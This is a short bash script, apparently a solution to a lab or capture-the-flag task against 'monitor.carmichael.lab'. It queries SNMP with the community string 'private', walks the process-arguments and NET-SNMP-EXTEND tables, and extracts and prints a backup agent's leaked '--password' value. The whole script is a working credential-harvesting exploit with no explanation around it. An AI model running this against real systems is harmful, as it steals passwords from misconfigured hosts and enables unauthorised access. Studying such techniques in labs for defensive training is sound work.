#!/bin/bash

TARGET="monitor.carmichael.lab"
COMMUNITY="private"

# Walk the process command-line table (hrSWRunParameters) first
PROCESS_ARGS=$(snmpwalk -v2c -c "${COMMUNITY}" "${TARGET}" \
    1.3.6.1.2.1.25.4.2.1.5 2>/dev/null)

# Walk the NET-SNMP-EXTEND-MIB subtree, where the backup-agent command
# line (and its --password argument) is actually leaked
EXTEND_OUTPUT=$(snmpwalk -v2c -c "${COMMUNITY}" "${TARGET}" \
    1.3.6.1.4.1.8072.1.3 2>/dev/null)

SECRET=$(printf '%s\n%s\n' "${PROCESS_ARGS}" "${EXTEND_OUTPUT}" \
    | grep -- '--password' \
    | sed -E 's/.*--password[[:space:]]+([^[:space:]"]+).*/\1/' \
    | head -n 1 \
    | cut -d' ' -f1)

echo "${SECRET}"
